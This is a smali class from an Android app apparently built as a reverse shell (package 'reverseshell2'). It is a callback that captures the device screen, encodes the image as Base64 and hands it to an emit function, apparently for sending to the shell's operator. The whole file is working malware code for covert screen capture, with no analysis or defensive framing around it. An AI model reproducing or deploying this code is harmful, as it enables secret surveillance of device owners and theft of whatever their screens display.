.class public Lcom/example/reverseshell2/screenCapture$1;
.super Ljava/lang/Object;
.implements Lkotlin/jvm/functions/Function1;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/example/reverseshell2/screenCapture;->onCreate(Landroid/os/Bundle;)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation

.annotation system Ldalvik/annotation/Signature;
    value = {
        "Ljava/lang/Object;",
        "Lkotlin/jvm/functions/Function1<",
        "Leu/bolt/screenshotty/Screenshot;",
        "Lkotlin/Unit;",
        ">;"
    }
.end annotation


# direct methods
.method public constructor <init>()V
    .locals 0

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public final invoke(Ljava/lang/Object;)Ljava/lang/Object;
    .locals 4

    :try_start_0
    check-cast p1, Leu/bolt/screenshotty/ScreenshotBitmap;

    invoke-virtual {p1}, Leu/bolt/screenshotty/ScreenshotBitmap;->getBitmap()Landroid/graphics/Bitmap;

    move-result-object v0

    new-instance v1, Ljava/io/ByteArrayOutputStream;

    invoke-direct {v1}, Ljava/io/ByteArrayOutputStream;-><init>()V

    sget-object v2, Landroid/graphics/Bitmap$CompressFormat;->PNG:Landroid/graphics/Bitmap$CompressFormat;

    const/16 v3, 0x64

    invoke-virtual {v0, v2, v3, v1}, Landroid/graphics/Bitmap;->compress(Landroid/graphics/Bitmap$CompressFormat;ILjava/io/OutputStream;)Z

    invoke-virtual {v1}, Ljava/io/ByteArrayOutputStream;->toByteArray()[B

    move-result-object v0

    const/4 v2, 0x0

    invoke-static {v0, v2}, Landroid/util/Base64;->encodeToString([BI)Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/example/reverseshell2/screenCapture;->emit(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :cond_done

    :catch_0
    move-exception v0

    const-string v0, ""

    invoke-static {v0}, Lcom/example/reverseshell2/screenCapture;->emit(Ljava/lang/String;)V

    :cond_done
    invoke-static {}, Lcom/example/reverseshell2/screenCapture;->finishSelf()V

    sget-object v0, Lkotlin/Unit;->INSTANCE:Lkotlin/Unit;

    return-object v0
.end method
